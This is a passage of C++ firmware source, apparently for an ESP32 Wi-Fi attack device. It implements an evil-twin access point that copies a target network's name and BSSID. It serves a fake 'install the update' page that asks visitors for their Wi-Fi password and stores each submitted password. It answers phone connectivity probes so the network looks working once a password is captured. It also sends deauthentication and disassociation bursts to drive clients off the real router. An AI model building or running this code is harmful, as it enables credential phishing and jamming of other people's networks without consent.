           ua.indexOf("CaptiveNetworkSupport") >= 0) os = 2;
  else if (ua.indexOf("Windows") >= 0) os = 3;
  else if (ua.indexOf("Mac OS") >= 0) os = 4;
  else if (ua.indexOf("Linux") >= 0) os = 5;
  for (int i = 0; i < gVisitorCount;) {
    // Keep captured visitors listed even after the idle window so their done
    // flag still suppresses the sign-in sheet for that device.
    if (nowMs - gVisitors[i].last > 120000 && !gVisitors[i].done) {
      for (int k = i; k + 1 < gVisitorCount; k++) gVisitors[k] = gVisitors[k + 1];
      gVisitorCount--;
    } else {
      i++;
    }
  }
  if (!makeVisitorRoom()) return;
  gVisitors[gVisitorCount].ip = key;
  gVisitors[gVisitorCount].os = os;
  gVisitors[gVisitorCount].last = nowMs;
  gVisitors[gVisitorCount].done = false;
  gVisitorCount++;
}

String htmlEscape(const String &in) {
  String out;
  out.reserve(in.length() + 8);
  for (size_t i = 0; i < in.length(); i++) {
    char c = in[i];
    if (c == '<') out += "&lt;";
    else if (c == '>') out += "&gt;";
    else if (c == '&') out += "&amp;";
    else if (c == '"') out += "&quot;";
    else if (c == '\'') out += "&#39;";
    else out += c;
  }
  return out;
}

void portalNoCache() {
  portal.sendHeader("Cache-Control", "no-store, no-cache, must-revalidate");
  portal.sendHeader("Pragma", "no-cache");
  portal.sendHeader("Connection", "close");
  portal.sendHeader("X-Content-Type-Options", "nosniff");
  portal.sendHeader("Referrer-Policy", "no-referrer");
}

void portalPage(bool bad, const char *err) {
  String page = FPSTR(PORTAL_HTML);
  String ssidEsc = htmlEscape(gPortalSsid);
  String errEsc = bad ? htmlEscape(String(err ? err : "")) : String();
  page.reserve(page.length() + ssidEsc.length() + errEsc.length() + 16);
  page.replace("%ERR%", errEsc);
  page.replace("%ERRSTYLE%", bad ? "block" : "none");
  page.replace("%SSID%", ssidEsc);
  portalNoCache();
  portal.send(200, "text/html; charset=utf-8", page);
}

// Confirmation never echoes the submitted password, only the network name.
void portalConnected() {
  String page = FPSTR(PORTAL_DONE_HTML);
  portalNoCache();
  portal.send(200, "text/html; charset=utf-8", page);
}

void IRAM_ATTR portalWifiEvent(arduino_event_id_t event) {
  if (event == ARDUINO_EVENT_WIFI_AP_STACONNECTED) gPortalStaEvent = true;
}

void portalBegin() {
  // WebServer::stop() does not drop handlers; register once per boot but
  // always re-open the listening socket when the portal is started again.
  static bool begun = false;
  if (!begun) {
  begun = true;
  static const char *hk[] = {"User-Agent"};
  portal.collectHeaders(hk, 1);
  portal.on("/", HTTP_GET, []() {
    noteVisitor();
    if (visitorDone(visitorKey())) { portalConnected(); return; }
    portalPage(false, "");
  });
  portal.on("/login", HTTP_POST, []() {
    noteVisitor();
    uint32_t key = visitorKey();
    if (visitorDone(key)) { portalConnected(); return; }
    String pass = portal.arg("pass");
    // A WPA2 passphrase is 8-63 chars. Reject blank/too-short posts without
    // consuming the visitor's one capture, so a typo can be corrected.
    if (pass.length() < 8) {
      portalPage(true, pass.length() == 0
                          ? "Enter your Wi-Fi password to install the update."
                          : "That password is too short. Check your Wi-Fi password and try again.");
      return;
    }
    if (pass.length() > 64) pass.remove(64);  // NVS log entry stays capped
    for (size_t i = 0; i < pass.length(); i++) {
      uint8_t c = (uint8_t)pass[i];
      if (c < 0x20 || c > 0x7e) {
        portalPage(true, "That password contains unsupported characters.");
        return;
      }
    }
    markVisitorDone(key);
    gPortalHits++;
    // Reply first; NVS + device-screen rail are flushed right after handleClient.
    portalFlushPendingCred();
    portalPendPush(gPortalSsid, pass);
    portalConnected();
  });
  portal.on("/login", HTTP_GET, []() {
    portal.sendHeader("Location", "http://192.168.4.1/", true);
    portal.send(302, "text/plain", "");
  });
  static const char *captive[] = {
      "/generate_204", "/gen_204", "/generate204",
      "/captiveportal/generate_204", "/mobile/status.php",
      "/check_network_status.txt", "/connectivity-check",
      "/connectivity-check.html", "/hotspot-detect.html",
      "/library/test/success.html", "/success.txt", "/ncsi.txt",
      "/connecttest.txt", "/redirect", "/canonical.html", "/portal",
      "/wpad.dat", "/favicon.ico"};
  for (size_t i = 0; i < sizeof(captive) / sizeof(captive[0]); i++) {
    portal.on(captive[i], HTTP_ANY, []() {
      noteVisitor();
      String uri = portal.uri();
      // Before a capture every probe gets the page so the sign-in sheet shows
      // up. Afterwards the probes must look like a working connection or the
      // phone keeps flagging the network as unauthenticated.
      if (visitorDone(visitorKey())) {
        portalNoCache();
        if (uri == "/generate_204" || uri == "/gen_204" ||
            uri == "/captiveportal/generate_204") {
          portal.send(204, "text/plain", "");
          return;
        }
        if (uri == "/hotspot-detect.html" || uri == "/library/test/success.html" ||
            uri == "/canonical.html") {
          portal.send(200, "text/html",
                      "<HTML><HEAD><TITLE>Success</TITLE></HEAD><BODY>Success</BODY></HTML>");
          return;
        }
        if (uri == "/ncsi.txt") { portal.send(200, "text/plain", "Microsoft NCSI"); return; }
        if (uri == "/connecttest.txt") { portal.send(200, "text/plain", "Microsoft Connect Test"); return; }
        if (uri == "/success.txt") {
          portal.send(200, "text/plain", "success");
          return;
        }
        portal.send(204, "text/plain", "");
        return;
      }
      if (uri == "/wpad.dat" || uri == "/favicon.ico") {
        portalNoCache();
        portal.send(404, "text/plain", "");
        return;
      }
      portalPage(false, "");
    });
  }
  portal.onNotFound([]() {
    noteVisitor();
    if (visitorDone(visitorKey())) {
      portalNoCache();
      portal.send(200, "text/plain", "");
      return;
    }
    portalPage(false, "");
  });
  // Immediate join signal even when the clone shares the target BSSID (the
  // sniffer suppresses its own assoc flag in that case).
  WiFi.onEvent(portalWifiEvent, ARDUINO_EVENT_WIFI_AP_STACONNECTED);
  }
  portal.begin();
}

// Saved-cred lookup mirrors wifi_tests::knownKeyFor so a WPA2 clone can reuse
// a key the device already stored (Pass Test, portal captures, saved logins).
String knownKeyFor(const String &ssid) {
  Preferences p;
  if (!p.begin("cydsavedLogins", true)) return String();
  String log = p.getString("log", "");
  p.end();
  int start = 0;
  String found;
  while (start < (int)log.length()) {
    int nl = log.indexOf('\n', start);
    if (nl < 0) nl = (int)log.length();
    String line = log.substring(start, nl);
    if (line.length()) {
      String ls, lp;
      if (credParseLine(line, ls, lp) && ls == ssid) found = lp;
    }
    start = nl + 1;
  }
  return found;
}

bool validWpa2Key(const String &k) {
  if (k.length() < 8 || k.length() > 63) return false;
  for (size_t i = 0; i < k.length(); i++) {
    uint8_t c = (uint8_t)k[i];
    if (c < 0x20 || c > 0x7E) return false;
  }
  return true;
}

bool staListHas(const wifi_sta_list_t &st, const uint8_t *mac) {
  int n = st.num;
  if (n > ESP_WIFI_MAX_CONN_NUM) n = ESP_WIFI_MAX_CONN_NUM;
  for (int i = 0; i < n; i++)
    if (memcmp(st.sta[i].mac, mac, 6) == 0) return true;
  return false;
}

bool portalSeenHas(const uint8_t *mac) {
  for (int i = 0; i < gPortalSeenCount; i++)
    if (memcmp(gPortalSeenMac[i], mac, 6) == 0) return true;
  return false;
}

void portalSeenAdd(const uint8_t *mac) {
  if (portalSeenHas(mac)) return;
  if (gPortalSeenCount < 12) {
    memcpy(gPortalSeenMac[gPortalSeenCount++], mac, 6);
    return;
  }
  for (int i = 0; i + 1 < 12; i++) memcpy(gPortalSeenMac[i], gPortalSeenMac[i + 1], 6);
  memcpy(gPortalSeenMac[11], mac, 6);
}

bool portalGuardWas(const uint8_t *mac) {
  for (int i = 0; i < gPortalGuardCount; i++)
    if (memcmp(gPortalGuardMac[i], mac, 6) == 0) return true;
  return false;
}

// Poll the clone's real station list. Every MAC that ever joined is remembered;
// a leave clears the short join hold and arms the next kick immediately.
int portalPollSta(uint32_t now, wifi_sta_list_t &st) {
  memset(&st, 0, sizeof(st));
  if (esp_wifi_ap_get_sta_list(&st) != ESP_OK) st.num = 0;
  int sta = st.num;
  if (sta < 0) sta = 0;
  if (sta > ESP_WIFI_MAX_CONN_NUM) sta = ESP_WIFI_MAX_CONN_NUM;
  bool changed = ((uint8_t)sta != gPortalStaCount);
  if (!changed) {
    for (int i = 0; i < sta; i++) {
      if (memcmp(gPortalStaMac[i], st.sta[i].mac, 6) != 0) {
        changed = true;
        break;
      }
    }
  }
  if (changed) {
    bool wasJoined = gPortalStaCount > 0;
    gPortalStaCount = (uint8_t)sta;
    for (int i = 0; i < sta; i++) {
      memcpy(gPortalStaMac[i], st.sta[i].mac, 6);
      portalSeenAdd(st.sta[i].mac);
    }
    if (wasJoined != (sta > 0)) {
      gPortalJoinUntil = 0;
      gPortalGuardCount = 0;
      memset(gPortalGuardMac, 0, sizeof(gPortalGuardMac));
      if (sta == 0) gLastKick = now - kPortalKickMs;
    }
  }
  return sta;
}

static void utf8Pop(String &s) {
  int n = s.length();
  if (n <= 0) return;
  int k = n - 1;
  while (k > 0 && (((uint8_t)s[k]) & 0xC0) == 0x80) k--;
  s.remove(k);
}

void clearPortalSession() {
  gPortalSsid = "";
  gPortalWpa2 = false;
  gPortalCh = 0;
  gPortalStaCount = 0;
  memset(gPortalStaMac, 0, sizeof(gPortalStaMac));
  gPortalSeenCount = 0;
  memset(gPortalSeenMac, 0, sizeof(gPortalSeenMac));
  gPortalGuardCount = 0;
  memset(gPortalGuardMac, 0, sizeof(gPortalGuardMac));
  gPortalJoinUntil = 0;
  gPortalLastPoll = 0;
  gPortalKickCursor = 0;
  gPortalKick = false;
  gLastKick = 0;
  gPortalStaEvent = false;
  gVisitorCount = 0;
  memset(gVisitors, 0, sizeof(gVisitors));
  memset(gPortalBssid, 0, sizeof(gPortalBssid));
  memset(gPortalOwnMac, 0, sizeof(gPortalOwnMac));
}

bool restoreControlAp() {
  WiFi.softAPdisconnect(true);
  delay(40);
  WiFi.mode(WIFI_AP);
  if (gDefaultMacValid) {
    uint8_t cur[6] = {0};
    esp_wifi_get_mac(WIFI_IF_AP, cur);
    if (memcmp(cur, gDefaultApMac, 6) != 0) {
      esp_wifi_stop();
      delay(40);
      esp_wifi_set_mac(WIFI_IF_AP, gDefaultApMac);
      esp_wifi_start();
      delay(40);
    }
  }
  String pass = readWebPass();
  bool ok = WiFi.softAP("CYDRA-CONTROL", pass.c_str(), gControlCh, 0, 8);
  if (!ok) {
    delay(120);
    WiFi.softAPdisconnect(true);
    delay(40);
    WiFi.mode(WIFI_AP);
    ok = WiFi.softAP("CYDRA-CONTROL", pass.c_str(), gControlCh, 0, 8);
  }
  restorePortalDns();
  restorePortalRadioPrefs();
  gPortalOn = false;
  clearPortalSession();
  gMode = M_IDLE;
  gHop = gControlCh;
  gHopAt = millis();
  gHopAway = false;
  gWasBusy = false;
  gHomeCh = 0;
  gPeekCh = 0;
  gControlApDown = !ok;
  return ok;
}

bool rollbackControlAp(const char *why) {
  bool ok = restoreControlAp();
  gMsg = String(why) + (ok ? "" : "; control AP restore failed");
  return false;
}

bool portalStart(int idx, int twin, const String &manualKey) {
  if (idx < 0 || idx >= gScanCount) {
    gMsg = "scan first, then pick a network";
    return false;
  }
  String baseSsid = gScan[idx].ssid;
  if (baseSsid == "(hidden)") {
    gMsg = "hidden SSID can't be cloned";
    return false;
  }
  if (gPortalOn) portalStop();               // already serving a twin
  if (twin < 0 || twin > 4) twin = 0;

  // Default style 0 is a full open clone: exact SSID + exact BSSID so the
  // phone merges it with the real AP. Style 4 auto-selects a WPA2 exact clone
  // (RSN) using the typed passphrase when given, else the key already saved
  // for this SSID; without a valid key it falls back to the open full clone.
  String known = knownKeyFor(baseSsid);
  bool openNet = gScan[idx].open;
  bool useWpa2 = false;
  bool wpa2Fallback = false;
  if (twin == 4) {
    if (openNet) {
      twin = 0;
      wpa2Fallback = true;
    } else if (manualKey.length()) {
      if (!validWpa2Key(manualKey)) {
        gMsg = "WPA2 key must be 8-63 printable characters";
        return false;
      }
      known = manualKey;
      useWpa2 = true;
    } else if (validWpa2Key(known)) {
      useWpa2 = true;
    } else {
      twin = 0;
      wpa2Fallback = true;
    }
  }
  String ssid = baseSsid;
  bool openExactWarn = false;
  if (useWpa2) {
    while (ssid.length() > 32) utf8Pop(ssid);
  } else if (twin == 0 || twin == 4) {
    while (ssid.length() > 32) utf8Pop(ssid);  // exact-name open clone
  } else if (twin == 1) {
    while (ssid.length() > 29) utf8Pop(ssid);
    ssid += "\u200B";
  } else if (twin == 2) {
    while (ssid.length() > 26) utf8Pop(ssid);
    ssid += "_Guest";
  } else {
    while (ssid.length() > 32) utf8Pop(ssid);
    openExactWarn = !openNet;
  }

  stopAll();
  if (gWpsState == WPS_RUN) wpsPixieStop();
  WiFi.softAPdisconnect(true);
  delay(80);
  WiFi.mode(WIFI_AP);
  delay(40);

  // Full clone (style 0) and WPA2 clone (style 4) copy the target BSSID.
  // Suffix styles (1, 2) and own-BSSID style 3 keep the control AP MAC.
  bool cloneBssid = (twin == 0 || twin == 4);
  uint8_t targetMac[6];
  memcpy(targetMac, gScan[idx].bssid, 6);
  bool bssidFail = false;
  if (cloneBssid) {
    uint8_t cur[6] = {0};
    esp_wifi_get_mac(WIFI_IF_AP, cur);
    if (memcmp(cur, targetMac, 6) != 0) {
      esp_wifi_stop();
      delay(80);
      bool setOk = esp_wifi_set_mac(WIFI_IF_AP, targetMac) == ESP_OK;
      esp_wifi_start();
      delay(80);
      memset(cur, 0, sizeof(cur));
      esp_wifi_get_mac(WIFI_IF_AP, cur);
      bssidFail = !setOk || memcmp(cur, targetMac, 6) != 0;
    }
    if (bssidFail) return rollbackControlAp("clone BSSID refused");
  }
  // Channels 12/13 need a 1-13 country; default "01" only allows 1-11.
  bool ch13 = gScan[idx].ch > 11;
  bool ccOk = !ch13 || portalSetCountry13();
  const char *apPass = useWpa2 ? known.c_str() : nullptr;
  if (!WiFi.softAP(ssid.c_str(), apPass, gScan[idx].ch, 0, 8)) {
    return rollbackControlAp((ch13 && !ccOk) ? "channel 12/13 unavailable"
                                             : "portal start failed");
  }
  if (cloneBssid) {
    uint8_t cur[6] = {0};
    if (esp_wifi_get_mac(WIFI_IF_AP, cur) != ESP_OK ||
        memcmp(cur, targetMac, 6) != 0) {
      return rollbackControlAp("clone BSSID mismatch");
    }
  }

  uint8_t prim = 0;
  wifi_second_chan_t sec = WIFI_SECOND_CHAN_NONE;
  esp_wifi_get_channel(&prim, &sec);
  if (prim != gScan[idx].ch) {
    esp_wifi_set_channel(gScan[idx].ch, WIFI_SECOND_CHAN_NONE);
    prim = 0;
    esp_wifi_get_channel(&prim, &sec);
  }
  bool chMismatch = (prim != gScan[idx].ch);
  gHop = gScan[idx].ch;
  gHopAt = millis();
  gPortalCh = gScan[idx].ch;
  memcpy(gPortalBssid, gScan[idx].bssid, 6);
  memset(gPortalOwnMac, 0, sizeof(gPortalOwnMac));
  if (esp_wifi_get_mac(WIFI_IF_AP, gPortalOwnMac) != ESP_OK)
    memset(gPortalOwnMac, 0, sizeof(gPortalOwnMac));

  // Clone dominance: keep beacons at the 100 TU driver minimum and enough
  // station slots for several phones; raise TX power (restored on stop).
  wifi_config_t apCfg;
  memset(&apCfg, 0, sizeof(apCfg));
  if (esp_wifi_get_config(WIFI_IF_AP, &apCfg) == ESP_OK) {
    bool cfgDirty = false;
    if (apCfg.ap.beacon_interval != 100) {
      apCfg.ap.beacon_interval = 100;
      cfgDirty = true;
    }
    if (apCfg.ap.max_connection < 4) {
      apCfg.ap.max_connection = 8;
      cfgDirty = true;
    }
    if (cfgDirty) esp_wifi_set_config(WIFI_IF_AP, &apCfg);
  }
  // Keep the clone client alive while it types in the portal: default 300 s
  // and 25 s both dropped idle phones mid-entry. A phone leaving sends a
  // disassoc, so a long timeout is safe.
#if defined(ESP_IDF_VERSION) && ESP_IDF_VERSION >= ESP_IDF_VERSION_VAL(4, 4, 0)
  if (!gPortalInactiveSaved) {
    uint16_t prevInactive = 300;
    if (esp_wifi_get_inactive_time(WIFI_IF_AP, &prevInactive) != ESP_OK)
      prevInactive = 300;
    gPortalOldInactive = prevInactive;
    gPortalInactiveSaved = true;
  }
  esp_err_t inactErr = esp_wifi_set_inactive_time(WIFI_IF_AP, 3600);
  if (inactErr == ESP_OK)
    Serial.println("[PORTAL] sta inactive timeout 3600s");
  else
    Serial.printf("[PORTAL] sta inactive err=%d\n", (int)inactErr);
#endif
  if (!gTxPowerSaved && esp_wifi_get_max_tx_power(&gPrevTxPower) == ESP_OK)
    gTxPowerSaved = true;
  if (!gRadioPrefsSaved) {
    gPrevSleep = WiFi.getSleep();
    gPrevReconnect = WiFi.getAutoReconnect();
    gRadioPrefsSaved = true;
  }
  esp_wifi_set_max_tx_power(78);
  WiFi.setAutoReconnect(false);
  WiFi.setSleep(false);

  // Wait for the softAP netif IP (never done in the hot loop). A zero IP
  // would bind DNS and DHCP opt 6 to 0.0.0.0, so fail the start instead.
  uint32_t ipWait = millis();
  while (WiFi.softAPIP() == IPAddress(0, 0, 0, 0) && millis() - ipWait < 1200) {
    delay(5);
    yield();
  }
  if (WiFi.softAPIP() == IPAddress(0, 0, 0, 0)) {
    return rollbackControlAp("portal start failed");
  }

  gPortalSsid = ssid;
  gPortalHits = 0;
  gPortalKicks = 0;
  gLastKick = 0;
  gPortalLastPoll = 0;
  gPortalJoinUntil = 0;
  gPortalStaCount = 0;
  memset(gPortalStaMac, 0, sizeof(gPortalStaMac));
  gPortalSeenCount = 0;
  memset(gPortalSeenMac, 0, sizeof(gPortalSeenMac));
  gPortalGuardCount = 0;
  memset(gPortalGuardMac, 0, sizeof(gPortalGuardMac));
  gPortalKickCursor = 0;
  gPortalStaEvent = false;
  gBeaconReq = 0;  // a pending beacon stop must not tear down a new portal
  gVisitorCount = 0;
  gPortalKick = true;
  gMode = M_PORTAL;
  gPortalOn = true;
  gPortalWpa2 = useWpa2;
  dns.setTTL(60);  // keep iOS from expiring the resolved address mid-fetch
  dns.setErrorReplyCode(DNSReplyCode::NoError);
  gDnsOk = dns.start(53, "*", WiFi.softAPIP());
  gDnsRetryAt = millis();
  portalBegin();  // registers handlers and opens HTTP before DHCP opt 6

  // DHCP option 6 last, back-to-back with DNS/HTTP: the first lease after
  // joining points at a bound resolver and a listening socket.
  esp_netif_t *apNetif = esp_netif_get_handle_from_ifkey("WIFI_AP_DEF");
  if (apNetif) {
    esp_netif_ip_info_t ipInfo;
    if (esp_netif_get_ip_info(apNetif, &ipInfo) == ESP_OK) {
      esp_err_t e = esp_netif_dhcps_stop(apNetif);
      if (e == ESP_OK || e == ESP_ERR_ESP_NETIF_DHCP_ALREADY_STOPPED) {
        if (esp_netif_get_dns_info(apNetif, ESP_NETIF_DNS_MAIN,
                                   &gPortalOldDns) != ESP_OK)
          memset(&gPortalOldDns, 0, sizeof(gPortalOldDns));
        uint8_t cur = 1;
        if (esp_netif_dhcps_option(apNetif, ESP_NETIF_OP_GET,
                                   ESP_NETIF_DOMAIN_NAME_SERVER, &cur,
                                   sizeof(cur)) == ESP_OK)
          gPortalOldDnsEnable = cur;
        esp_netif_dns_info_t dnsInfo = {};
        dnsInfo.ip.type = ESP_IPADDR_TYPE_V4;
        dnsInfo.ip.u_addr.ip4 = ipInfo.ip;
        esp_err_t d = esp_netif_set_dns_info(apNetif, ESP_NETIF_DNS_MAIN, &dnsInfo);
        uint8_t en = 1;
        esp_err_t o = esp_netif_dhcps_option(apNetif, ESP_NETIF_OP_SET,
                                             ESP_NETIF_DOMAIN_NAME_SERVER, &en,
                                             sizeof(en));
        if (d != ESP_OK || o != ESP_OK)
          Serial.printf("[PORTAL] dns apply err=%d/%d\n", (int)d, (int)o);
        gPortalDnsSaved = true;
        esp_err_t s = esp_netif_dhcps_start(apNetif);
        if (s != ESP_OK && s != ESP_ERR_ESP_NETIF_DHCP_ALREADY_STARTED)
          Serial.printf("[PORTAL] dhcps start err=%d\n", (int)s);
      }
    }
  }

  wifi_tests::sniffSetCloneMac(gPortalOwnMac);
  wifi_tests::sniffAssocPending();
  wifi_tests::wifiSetProbeLearning(false);
  wifi_tests::sniffStart(gScan[idx].bssid, gScan[idx].ch);

  String tag;
  if (useWpa2) tag = manualKey.length() ? " (WPA2 exact, typed key)" : " (WPA2 exact, saved key)";
  else if (wpa2Fallback && !openNet) tag = " (open, no saved key)";
  else if (openNet) tag = (twin == 0) ? " (open full clone)" : (twin == 3) ? " (open own bssid)" : " (open)";
  else if (openExactWarn) tag = " (open, no saved key)";
  else tag = (twin == 0) ? " (open full clone)" : " (open twin)";
  if (chMismatch) tag += " ch mismatch";
  gControlApDown = false;
  gMsg = String("portal up on '") + ssid + "'" + tag;
  return true;
}

void portalStop() {
  if (!gPortalOn) return;
  portalFlushPendingCred();
  gPortalOn = false;
  portal.stop();
  dns.stop();
  gDnsOk = false;
  wifi_tests::sniffStop();
  wifi_tests::wifiSetProbeLearning(true);
  clearPortalSession();
  wifi_tests::railClear();
  bool ok = restoreControlAp();
  gMode = M_IDLE;
  gMsg = ok ? "portal stopped" : "portal stop: control AP restore failed";
}

// True only while a real join-progress window is open; keeps the epoch check
// from latching after ~24.8 days of uptime when millis() passes 2^31.
static inline bool portalJoinHeld(uint32_t now) {
  return gPortalJoinUntil != 0 &&
         (int32_t)(now - gPortalJoinUntil) < 0;
}

// Broadcast deauth from the clone BSSID one frame at a time so the softAP
// station list is re-checked between frames and the burst aborts the moment
// a phone joins. Mirrors wifi_tests::sendDeauth's 12-frame burst.
static int portalBroadcastDeauth(wifi_sta_list_t &st) {
  static const uint8_t reasons[3] = {0x07, 0x01, 0x02};
  static uint8_t reasonIdx = 0;
  static uint16_t seq = 0;
  uint8_t reason = reasons[reasonIdx++ % 3];
  int frames = 0;
  for (int repeat = 0; repeat < 3; repeat++) {
    for (int dir = 0; dir < 4; dir++) {
      if (portalPollSta(millis(), st) > 0 || gPortalStaEvent) return frames;
      uint8_t f[26] = {0};
      f[0] = (dir & 1) ? 0xA0 : 0xC0;  // deauth / disassoc
      bool toSta = (dir < 2);
      if (toSta) {
        memset(f + 4, 0xFF, 6);
        memcpy(f + 10, gPortalBssid, 6);
        memcpy(f + 16, gPortalBssid, 6);
      } else {
        memcpy(f + 4, gPortalBssid, 6);
        memset(f + 10, 0xFF, 6);
        memcpy(f + 16, gPortalBssid, 6);
      }
      uint16_t sc = (uint16_t)((seq++ & 0x0FFF) << 4);
      f[22] = (uint8_t)(sc & 0xFF);
      f[23] = (uint8_t)(sc >> 8);
      f[24] = reason;
      esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, f, sizeof(f), true);
      for (uint8_t i = 0; err == ESP_ERR_NO_MEM && i < 20; i++) {
        delayMicroseconds(180);
        if ((i & 3) == 3) yield();
        err = esp_wifi_80211_tx(WIFI_IF_AP, f, sizeof(f), true);
      }
      if (err == ESP_OK) frames++;
      // Keep DNS/HTTP moving between frames of a burst.
      dns.processNextRequest();
      if (dir & 1) {
        portal.handleClient();
        portalFlushPendingCred();
      }
    }
  }
  return frames;
}

// --------------------------------------------------------------------------
// engines tick
// --------------------------------------------------------------------------
void tick() {
  if (gStopAt && millis() - gStopAt < 250) return;

  // Portal owns the radio: run its reliability loop before any engine so
  // nothing can hop, scan or overwrite the channel while the clone is up.
  if (gPortalOn) {
    uint32_t now = millis();
    uint32_t tickStart = now;

    // 0) Service the captive resolver and page even inside a long tick.
    dns.processNextRequest();
    portal.handleClient();
    portalFlushPendingCred();

    // 1) Pin the clone to its target channel; restore immediately on drift.
    uint8_t ch = 0;
    wifi_second_chan_t sec = WIFI_SECOND_CHAN_NONE;
    if (esp_wifi_get_channel(&ch, &sec) != ESP_OK || ch != gPortalCh)
      esp_wifi_set_channel(gPortalCh, WIFI_SECOND_CHAN_NONE);

    // 2) DNS must stay live: retry the bind if it failed at start.
    if (!gDnsOk && now - gDnsRetryAt >= 500) {
      gDnsRetryAt = now;
      dns.setTTL(60);
      gDnsOk = dns.start(53, "*", WiFi.softAPIP());
    }

    // 3) Poll the clone's station list every 25 ms. Joined stations are
    //    sacred: never unicast them, never broadcast while any is associated.
    wifi_sta_list_t st;
    st.num = 0;
    if (now - gPortalLastPoll >= kPortalStaPollMs) {
      gPortalLastPoll = now;
      portalPollSta(now, st);

      // Short join-progress window renewed only by real handshake frames:
      // assoc/auth/EAPOL latched by the sniffer, AP_STACONNECTED, or a MAC
      // newly showing the sniffer's guard. Stale guards never extend it.
      bool progress = wifi_tests::sniffAssocPending();
      if (gPortalStaEvent) {
        gPortalStaEvent = false;
        progress = true;
      }
      wifi_tests::ClientRef cl[24];
      int cn = wifi_tests::sniffCopy(cl, 24);
      uint8_t guards[16][6];
      int gn = 0;
      for (int i = 0; i < cn && gn < 16; i++) {
        const uint8_t *mac = cl[i].mac;
        if (mac[0] & 0x01) continue;
        if (memcmp(cl[i].ap, gPortalBssid, 6) != 0) continue;
        if (memcmp(mac, gPortalOwnMac, 6) == 0 ||
            memcmp(mac, gPortalBssid, 6) == 0) continue;
        if (!wifi_tests::sniffGuardProtected(mac)) continue;
        if (!portalGuardWas(mac)) progress = true;
        memcpy(guards[gn++], mac, 6);
      }
      gPortalGuardCount = (uint8_t)gn;
      if (gn) memcpy(gPortalGuardMac, guards, (size_t)gn * 6);
      else memset(gPortalGuardMac, 0, sizeof(gPortalGuardMac));
      if (progress) gPortalJoinUntil = now + kPortalJoinHoldMs;
    }

    // 4) Kick every 120-180 ms while the clone is empty; while it has
    //    clients only unicast non-joined real-AP clients at 200-300 ms.
    //    Tiny bursts keep DNS/HTTP responsive.
    if (gPortalKick) {
      uint32_t interval = gPortalStaCount ? kPortalJoinedKickMs : kPortalKickMs;
      if (now - gLastKick >= interval) {
        // Re-poll right before sending so a station that joined since the
        // last poll is never kicked and never sees a broadcast.
        int sta = portalPollSta(now, st);
        gLastKick = now;
        wifi_tests::ClientRef clients[24];
        int n = wifi_tests::sniffCopy(clients, 24);
        int kicked = 0;
        for (int k = 0; k < n && kicked < kPortalUnicastBudget; k++) {
          int i = (gPortalKickCursor + k) % n;
          const wifi_tests::ClientRef &orig = clients[i];
          if (orig.mac[0] & 0x01) continue;  // never broadcast/multicast
          if (orig.ap[0] & 0x01) continue;
          if (memcmp(orig.ap, gPortalBssid, 6) != 0) continue;
          if (memcmp(orig.mac, gPortalOwnMac, 6) == 0) continue;
          if (memcmp(orig.mac, gPortalBssid, 6) == 0) continue;
          // Re-poll before every unicast: a station that joined our clone
          // since the last poll must be skipped, never kicked.
          sta = portalPollSta(millis(), st);
          if (staListHas(st, orig.mac)) continue;  // own STA list always wins
          if (wifi_tests::sniffGuardProtected(orig.mac)) continue;
          wifi_tests::ClientRef c = orig;
          c.ch = 0;  // no retune from the kick path
          wifi_tests::sendDeauth(c);
          gSent++;
          gPortalKicks++;
          kicked++;
          gPortalKickCursor = (uint8_t)((i + 1) % n);
          dns.processNextRequest();
          portal.handleClient();
          portalFlushPendingCred();
        }
        // Broadcast from the target BSSID every tick while no clone client
        // exists and no short join hold is active, regardless of unicasts.
        uint32_t bnow = millis();
        bool joinHeld = portalJoinHeld(bnow);
        if (sta == 0 && !joinHeld && !gPortalStaEvent) {
          // Last check right before broadcast: a joiner may have landed
          // while the unicast bursts above were on air.
          sta = portalPollSta(bnow, st);
          bnow = millis();
          joinHeld = portalJoinHeld(bnow);
          if (sta == 0 && !joinHeld && !gPortalStaEvent) {
            int bf = portalBroadcastDeauth(st);
            if (bf > 0) {
              gSent++;
              gPortalKicks++;
            }
          }
        }
      }
    }
    portalFlushPendingCred();
    uint32_t dt = millis() - tickStart;
    if (dt > 200)
      Serial.printf("[PORTAL] slow loop %lums sta=%u\n", (unsigned long)dt,
                    (unsigned)gPortalStaCount);
    static uint32_t lastStat = 0;
    uint32_t nowLog = millis();
    if ((uint32_t)(nowLog - lastStat) >= 5000) {
      lastStat = nowLog;
      Serial.printf("[PORTAL] join=%u seen=%u vis=%d hits=%u kicks=%lu\n",
                    (unsigned)gPortalStaCount, (unsigned)gPortalSeenCount,
                    (int)gVisitorCount, (unsigned)gPortalHits,
                    (unsigned long)gPortalKicks);
    }
    return;
  }

  ptStep();

  if (gScanPending) {
    // Blocking scan (200 ms/channel, ~3 s) is reliable on this board where
    // the async scan never completes; the HTTP handler already replied.
    bool ar = WiFi.getAutoReconnect();
    WiFi.setAutoReconnect(false);
    WiFi.disconnect(false, false);  // stale STA connect aborts scans
    int r = WiFi.scanNetworks(false, true, false, 200);
    WiFi.setAutoReconnect(ar);
    if (r >= 0) {
      collectScan(r);
      gScanErr = "";
    } else {
      gScanPending = false;
      gScanCount = 0;
      gScanErr = "scan failed";
      esp_wifi_scan_stop();  // scanDelete alone leaves WIFI_SCANNING_BIT set
      WiFi.scanDelete();
      gMsg = "scan failed";
    }
    if (gApOn) {
      // A blocking scan can leave the radio in STA/AP_STA or on another
      // channel; bring the control AP back before serving the next request.
      WiFi.mode(WIFI_AP);
      esp_wifi_set_channel(gControlCh, WIFI_SECOND_CHAN_NONE);
      gHopAway = false;
      gWasBusy = false;
      gHomeCh = 0;
      gPeekCh = 0;
      syncHop();
    }
  }

  if (gWpsState == WPS_SCAN) {
    uint32_t scanElapsed = millis() - gWpsScanT0;
    if (scanElapsed > 6000) {
      wpsScanStop("wps scan done");
    } else {
      if (scanElapsed > (uint32_t)gWpsScanCh * 420 && gWpsScanCh < 13)
        gWpsScanCh++;
      if (!apBusy()) {
        // No phone on the control AP: normal fast sweep across 1-13.
        gWasBusy = false;
        gHomeCh = 0;
        gHopAway = false;
        if (curChannel() != gWpsScanCh) {
          esp_wifi_set_channel(gWpsScanCh, WIFI_SECOND_CHAN_NONE);
          syncHop();
        }
      } else {
        // Phone is associated: dwell on its channel and only peek briefly.
        if (!gWasBusy) {
          gWasBusy = true;
          gHomeCh = curChannel();
          gHopAway = false;
          gHopAt = millis();
        }
        if (gHopAway) {
          if (millis() - gHopAt >= 70) {
            gHopAt = millis();
            gHop = gHomeCh;
            esp_wifi_set_channel(gHomeCh, WIFI_SECOND_CHAN_NONE);
            gHopAway = false;
          }
